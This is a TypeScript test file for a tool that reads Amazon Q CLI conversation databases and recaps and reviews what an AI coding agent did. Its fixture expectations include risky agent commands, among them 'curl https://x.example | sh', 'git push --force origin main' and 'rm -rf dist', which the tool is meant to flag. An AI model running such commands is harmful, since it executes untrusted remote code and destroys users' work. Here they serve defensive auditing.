import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { AMAZONQ_NO_EXIT, AMAZONQ_NO_RESULT, AmazonQConversation, amazonQDataDir, amazonQTime, findAmazonQSessions, isAmazonQDatabase, loadAmazonQSession, newestAmazonQFolders } from "../src/amazon-q-session.ts";
import { parseArgs } from "../src/cli.ts";
import { listSessions, sessionsText } from "../src/session-list.ts";
import { buildRecap, pickSession, recapText, type ParsedSession, type TranscriptMeta } from "../src/session-recap.ts";
import { reviewOf } from "../src/session-review.ts";
import { agentOfFile, findSessions, loadSession, nearestSessionFolder, newestSessionFolders } from "../src/sessions.ts";
import { hasSqlite3 } from "./support/opencode-fixture.mjs";
import { MAIN_ID, OLD_ID, oldStory, T0, conversationState, mainStory, writeAmazonQDb } from "./support/amazon-q-fixture.mjs";
import { removeTempDir } from "./support/tmp.ts";

// Amazon Q CLI (github.com/aws/amazon-q-developer-cli) keeps every folder's conversation in one SQLite file,
// <data local dir>/amazon-q/data.sqlite3: `conversations (key, value)`, key the folder, value the JSON of
// ConversationState (history of { user, assistant, request_metadata }). The shapes come from tag v1.19.7 (commit
// cf39ab6: crates/chat-cli/src/util/paths.rs, database/sqlite_migrations, cli/chat/conversation.rs, message.rs,
// tools/); the fixtures (support/amazon-q-fixture.mjs) are written by hand, nothing was installed or run. The story:
// a read, a batch (one search fails), a write making a test with a skip, a read of a missing file, an edit, a failing
// run, the skip removed with an edit, a failed edit, an insert, an append to ~, a passing run, a write outside the
// folder, other tools (not touches), a force push, a validation error, a build whose result is not JSON, a write with
// new_str, a call with no result, and a refused rm.

const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "vibe-atlas-amazonq-")));
afterAll(() => removeTempDir(tmp));
const ROOT = path.join(tmp, "work", "app");
const HOME = path.join(ROOT, "home");
const OLD_DIR = path.join(tmp, "work", "old");
fs.mkdirSync(path.join(ROOT, "src"), { recursive: true });
fs.mkdirSync(path.join(OLD_DIR, "src"), { recursive: true });
const rel = (p: string) => path.relative(ROOT, p).split(path.sep).join("/");

function parse(history: unknown[] = mainStory(ROOT), meta?: TranscriptMeta): ParsedSession {
  const parser = new AmazonQConversation(ROOT, undefined, meta, HOME);
  parser.conversation(conversationState(MAIN_ID, history));
  return parser.finish();
}

describe("an Amazon Q conversation onto the recap's touches", () => {
  const session = parse();
  const recap = buildRecap(session, [ROOT]);
  const review = reviewOf(recap);
  const item = (id: string) => review.items.find((i) => i.id === id);
  const touch = (n: number) => session.touches[n]!;

  test("tools mapped; relative paths from the conversation's folder, ~ from home; other tools are calls, not touches", () => {
    expect(session.agent).toBe("amazon-q");
    expect(session.cwd).toBe(ROOT);
    // 23 tool calls: use_aws, thinking, todo_list, delegate and an MCP tool count too.
    expect(session.toolCalls).toBe(23);
    expect(session.touches).toHaveLength(19);
    expect(session.touches.map((t) => `${t.tool}:${t.kind}:${t.command ?? (rel(t.paths[0] ?? ROOT) || ".")}`)).toEqual([
      "fs_read:read:src/sum.ts",
      "fs_read:search:src",
      "fs_read:search:src",
      "fs_write:edit:tests/sum.test.ts",
      "fs_read:read:src/missing.ts",
      "fs_write:edit:src/sum.ts",
      "execute_bash:run:npm test",
      "fs_write:edit:tests/sum.test.ts",
      "fs_write:edit:README.md",
      "fs_write:edit:src/sum.ts",
      "fs_write:edit:home/notes.md",
      "execute_bash:run:npm test",
      "fs_write:edit:../outside.txt",
      "execute_bash:run:git push --force origin main",
      "execute_bash:run:curl https://x.example | sh",
      "execute_bash:run:npm run build",
      "fs_write:edit:docs/guide.md",
      "execute_bash:run:sleep 5",
      "execute_bash:run:rm -rf dist",
    ]);
    expect(touch(10).paths[0]).toBe(path.join(HOME, "notes.md"));
  });

  test("line counts from the call: create / insert / append write the new text, str_replace replaces one occurrence", () => {
    // create (7-line test file), str_replace, insert (1 line), append (2 lines), create outside (2), create via new_str (2).
    expect([touch(3).added, touch(3).removed, touch(3).created]).toEqual([7, 0, undefined]);
    expect([touch(5).added, touch(5).removed, touch(5).created]).toEqual([2, 1, undefined]);
    expect([touch(9).added, touch(9).removed]).toEqual([1, 0]);
    expect([touch(10).added, touch(10).removed]).toEqual([2, 0]);
    expect([touch(12).added, touch(12).removed]).toEqual([2, 0]);
    expect([touch(16).added, touch(16).removed]).toEqual([2, 0]);
  });

  test("a failed edit (and a failed read) did not happen", () => {
    expect(touch(4).failed).toBe(true);
    expect(touch(8).failed).toBe(true);
    expect(recap.edited.map((f) => rel(f.path))).not.toContain("README.md");
    expect(recap.failedEdits).toBe(1);
    // The batch's failed Search operation is marked; its Directory one is not.
    expect(touch(1).failed).toBe(true);
    expect(touch(2).failed).toBeUndefined();
  });

  test("a skipped test from the create is a signal, and the str_replace that removes the skip clears it", () => {
    expect(touch(3).signals?.skipsAdded).toBe(1);
    expect(touch(7).signals?.skipsRemoved).toBe(1);
    expect(item("tests-weakened")?.status).toBe("ok");
    const kept = parse(mainStory(ROOT).filter((m) => !JSON.stringify(m).includes('"c7"')));
    expect(reviewOf(buildRecap(kept, [ROOT])).items.find((i) => i.id === "tests-weakened")?.status).toBe("look");
  });

  test("commands: the JSON exit_status, refusals / validation errors that never ran, and unknown ones with the reason", () => {
    expect([touch(6).exit, touch(6).failed, touch(6).summary]).toEqual([1, true, "fail"]);
    expect([touch(11).exit, touch(11).failed, touch(11).summary]).toEqual([0, undefined, "pass"]);
    expect([touch(13).exit, touch(13).failed]).toEqual([0, undefined]);
    // Validation error: it never ran.
    expect(touch(14).notRun).toBe(true);
    // A Success result that is not the tool's JSON: no exit code.
    expect(touch(15).resultUnknown).toBe(AMAZONQ_NO_EXIT);
    expect(touch(15).exit).toBeUndefined();
    // No result: the session stopped while it ran.
    expect(touch(17).resultUnknown).toBe(AMAZONQ_NO_RESULT);
    // Declined by the person (CancelledToolUses): it never ran.
    expect(touch(18).notRun).toBe(true);
  });

  test("a path outside the folder is named; checks and risky commands work as for the other agents", () => {
    expect(recap.outside.map((f) => path.basename(f.path))).toEqual(["outside.txt"]);
    expect(item("commands")?.detail).toMatch(/force push/);
    expect(recap.source).toBe("amazon-q");
    expect(recap.checks?.slice(0, 2).map((c) => `${c.kind}:${c.outcome}`)).toEqual(["test:fail", "test:pass"]);
  });

  test("a command's tool name execute_cmd (Windows) is a run too", () => {
    const history = [
      {
        user: { additional_context: "", env_context: { env_state: null }, content: { Prompt: { prompt: "hi" } }, timestamp: new Date(T0).toISOString(), images: null },
        assistant: { ToolUse: { message_id: "m1", content: "", tool_uses: [{ id: "w1", name: "execute_cmd", orig_name: "execute_cmd", args: { command: "dir" }, orig_args: { command: "dir" } }] } },
        request_metadata: null,
      },
      {
        user: { additional_context: "", env_context: { env_state: null }, content: { ToolUseResults: { tool_use_results: [{ tool_use_id: "w1", content: [{ Json: { exit_status: "0", stdout: "ok", stderr: "" } }], status: "Success" }] } }, timestamp: null, images: null },
        assistant: { Response: { message_id: "m2", content: "done" } },
        request_metadata: null,
      },
    ];
    const s = parse(history);
    expect(s.touches).toHaveLength(1);
    expect([s.touches[0]!.tool, s.touches[0]!.kind, s.touches[0]!.command, s.touches[0]!.exit]).toEqual(["execute_cmd", "run", "dir", 0]);
  });

  test("times: a prompt's timestamp and a request's start and end; the session's first and last", () => {
    expect(session.start).toBe(T0);
    expect(session.end).toBe(T0 + 12_000);
    expect(session.firstPrompt).toBe(T0);
    // Each touch has the time of the entry whose user message carried its result (or of its call).
    expect(touch(0).at).toBe(T0 + 4_000);
    expect(touch(5).at).toBe(T0 + 6_000);
    expect(touch(13).at).toBe(T0 + 10_000);
    expect(touch(18).at).toBe(T0 + 12_000);
    expect(touch(17).at).toBe(T0 + 8_000);
  });

  test("the first prompt goes to the meta only when asked; tool results and a declined call are not prompts", () => {
    const meta: TranscriptMeta = { wantPrompt: true };
    parse(mainStory(ROOT), meta);
    expect(meta.prompt).toBe("Make sum handle empty arguments");
    const quiet: TranscriptMeta = {};
    parse(mainStory(ROOT), quiet);
    expect(quiet.prompt).toBeUndefined();
    const late: TranscriptMeta = { wantPrompt: true };
    const s = parse(mainStory(ROOT).slice(1), late);
    expect(late.prompt).toBeUndefined();
    expect(s.firstPrompt).toBeUndefined();
  });

  test("a history array on its own is read too", () => {
    const parser = new AmazonQConversation(ROOT, undefined, undefined, HOME);
    parser.conversation(mainStory(ROOT));
    expect(parser.finish().toolCalls).toBe(23);
  });
});

describe("Amazon Q's times and data folder", () => {
  test("RFC 3339 with an offset, Z, milliseconds, seconds, and what is not a time", () => {
    expect(amazonQTime("2026-12-20T18:00:00+08:00")).toBe(T0);
    expect(amazonQTime("2026-12-20T10:00:00Z")).toBe(T0);
    expect(amazonQTime("2026-12-20T10:00:00.250Z")).toBe(T0 + 250);
    expect(amazonQTime(T0)).toBe(T0);
    expect(amazonQTime(1_766_224_800)).toBe(1_766_224_800_000);
    expect(amazonQTime(0)).toBeUndefined();
    expect(amazonQTime("")).toBeUndefined();
    expect(amazonQTime("not a date")).toBeUndefined();
  });

  test("per system: macOS Application Support, XDG on Linux, LOCALAPPDATA on Windows, and the override", () => {
    const kept = [process.env.VIBE_ATLAS_AMAZONQ_DIR];
    delete process.env.VIBE_ATLAS_AMAZONQ_DIR;
    try {
      const P = path.posix;
      const W = path.win32;
      const home = P.join("/home", "ana");
      expect(amazonQDataDir({ HOME: home }, "darwin")).toBe(P.join(home, "Library", "Application Support", "amazon-q"));
      expect(amazonQDataDir({ HOME: home }, "linux")).toBe(P.join(home, ".local", "share", "amazon-q"));
      expect(amazonQDataDir({ HOME: home, XDG_DATA_HOME: "/x/data" }, "linux")).toBe(P.join("/x/data", "amazon-q"));
      // A relative XDG_DATA_HOME is ignored (the XDG rule).
      expect(amazonQDataDir({ HOME: home, XDG_DATA_HOME: "rel" }, "linux")).toBe(P.join(home, ".local", "share", "amazon-q"));
      const winHome = "C:\\Users\\Ana Li";
      expect(amazonQDataDir({ USERPROFILE: winHome, LOCALAPPDATA: "C:\\Users\\Ana Li\\AppData\\Local" }, "win32")).toBe(W.join("C:\\Users\\Ana Li\\AppData\\Local", "amazon-q"));
      expect(amazonQDataDir({ USERPROFILE: winHome }, "win32")).toBe(W.join(winHome, "AppData", "Local", "amazon-q"));
      expect(amazonQDataDir({ VIBE_ATLAS_AMAZONQ_DIR: "/o" }, "darwin")).toBe("/o");
    } finally {
      process.env.VIBE_ATLAS_AMAZONQ_DIR = kept[0];
    }
  });

  test("the test run's own data folder does not exist", () => {
    expect(fs.existsSync(amazonQDataDir({}))).toBe(false);
  });
});

const dataDir = path.join(tmp, "amazonq-data");
const env = { VIBE_ATLAS_AMAZONQ_DIR: dataDir };
const canRead = hasSqlite3() || !!globalThis.Bun;
let dbFile = "";

beforeAll(async () => {
  dbFile = await writeAmazonQDb(dataDir, [
    { key: ROOT, state: conversationState(MAIN_ID, mainStory(ROOT)) },
    { key: OLD_DIR, state: conversationState(OLD_ID, oldStory(OLD_DIR)) },
    // A row that is not a conversation is skipped, not an error.
    { key: path.join(tmp, "work", "junk"), state: "not json" },
    { key: path.join(tmp, "work", "nohistory"), state: { conversation_id: "x" } },
  ]);
});

describe.skipIf(!canRead)("Amazon Q's conversation database", () => {
  test("sessions are found by the folder they ran in; the newest conversation of the folder first", async () => {
    const found = await findAmazonQSessions([ROOT], env);
    expect(found.map((s) => s.id)).toEqual([MAIN_ID]);
    expect(found[0]).toMatchObject({ agent: "amazon-q", file: dbFile, cwd: ROOT });
    expect(found[0]!.modified).toBe(T0 + 12_000);
    expect((await findAmazonQSessions([OLD_DIR], env)).map((s) => s.id)).toEqual([OLD_ID]);
    expect(await findAmazonQSessions([path.join(tmp, "nothing")], env)).toEqual([]);
    // A symlinked folder finds the conversation recorded under its real path too.
    const link = path.join(tmp, "app-link");
    try {
      fs.symlinkSync(ROOT, link);
    } catch {
      // Windows without the privilege: covered by the real path the callers pass.
    }
    expect((await findAmazonQSessions([ROOT, fs.realpathSync(ROOT)], env)).map((s) => s.id)).toEqual([MAIN_ID]);
  });

  test("the newest folders are the conversations' keys, newest first", async () => {
    const folders = await newestAmazonQFolders(env, 10);
    expect(folders.map((f) => f.dir)).toEqual([ROOT, OLD_DIR]);
  });

  test("a conversation is read with its first prompt", async () => {
    const [found] = await findAmazonQSessions([ROOT], env);
    const meta: TranscriptMeta = { wantPrompt: true };
    const parsed = await loadAmazonQSession(found!, ROOT, meta, env);
    expect(parsed.id).toBe(MAIN_ID);
    expect(parsed.agent).toBe("amazon-q");
    expect(parsed.toolCalls).toBe(23);
    expect(parsed.start).toBe(T0);
    expect(parsed.end).toBe(T0 + 12_000);
    expect(meta.prompt).toBe("Make sum handle empty arguments");
    expect(meta.title).toBeUndefined();
  });

  test("an older conversation in another folder is read", async () => {
    const [found] = await findAmazonQSessions([OLD_DIR], env);
    const parsed = await loadAmazonQSession(found!, OLD_DIR, undefined, env);
    expect(parsed.touches.map((t) => `${t.tool}:${t.kind}`)).toEqual(["fs_read:read", "fs_write:edit", "execute_bash:run"]);
    expect(parsed.touches[1]!.added).toBe(2);
    expect(parsed.touches[1]!.removed).toBe(1);
    expect(parsed.touches[2]!.exit).toBe(0);
  });

  test("sessions lists it as Amazon Q CLI", async () => {
    const list = await listSessions([ROOT], { env, agent: "amazon-q" });
    expect(list.rows.map((r) => r.agent)).toEqual(["amazon-q"]);
    expect(list.rows[0]).toMatchObject({ id: MAIN_ID });
    const text = sessionsText(list);
    expect(text).toContain("Amazon Q CLI");
    expect(text).toContain("3 files edited in tests, src");
  });

  test("found next to the other agents, and from a subfolder", async () => {
    expect((await findSessions([ROOT], "auto", env)).map((s) => s.agent)).toEqual(["amazon-q"]);
    expect(await findSessions([ROOT], "crush", env)).toEqual([]);
    expect((await newestSessionFolders("amazon-q", env)).map((f) => f.dir)).toEqual([ROOT, OLD_DIR]);
    expect(await nearestSessionFolder(path.join(ROOT, "src"), "amazon-q", env)).toBe(ROOT);
  });

  test("a data.sqlite3 given by path is Amazon Q's; it stands for its newest conversation, in the folder of its key", async () => {
    expect(await isAmazonQDatabase(dbFile)).toBe(true);
    const fake = path.join(tmp, "fake", "data.sqlite3");
    fs.mkdirSync(path.dirname(fake), { recursive: true });
    fs.writeFileSync(fake, "not a database");
    expect(await isAmazonQDatabase(fake)).toBe(false);
    expect(await isAmazonQDatabase(path.join(tmp, "other.db"))).toBe(false);
    expect(await agentOfFile(dbFile)).toBe("amazon-q");
    const session = await loadSession(await pickSession([], dbFile, path.join(tmp, "elsewhere")), path.join(tmp, "elsewhere"));
    expect(session.agent).toBe("amazon-q");
    expect(session.id).toBe(MAIN_ID);
    expect(session.cwd).toBe(ROOT);
  });

  test("a database from before migration 7 (no conversations table) has no sessions", async () => {
    const oldDir = path.join(tmp, "amazonq-old");
    await writeAmazonQDb(oldDir, [], { conversations: false });
    expect(await findAmazonQSessions([ROOT], { VIBE_ATLAS_AMAZONQ_DIR: oldDir })).toEqual([]);
    expect(await newestAmazonQFolders({ VIBE_ATLAS_AMAZONQ_DIR: oldDir })).toEqual([]);
  });

  test("the text recap names Amazon Q and the session", async () => {
    const [found] = await findAmazonQSessions([ROOT], env);
    const text = recapText(buildRecap(await loadSession(found!, ROOT), [ROOT]));
    expect(text).toContain(`Amazon Q CLI session ${MAIN_ID.slice(0, 8)}`);
    expect(text).toContain("Before you trust it");
  });
});

describe("the command line", () => {
  test("--agent amazon-q", () => {
    expect(parseArgs(["recap", "--agent", "amazon-q"], {})).toMatchObject({ command: "recap", agent: "amazon-q" });
    expect(parseArgs(["sessions", "--agent", "amazon-q"], {})).toMatchObject({ command: "sessions", agent: "amazon-q" });
    expect(parseArgs(["setup", "--write", "amazon-q"], {})).toMatchObject({ command: "setup", setupWrite: { action: "write", agent: "amazon-q" } });
  });
});
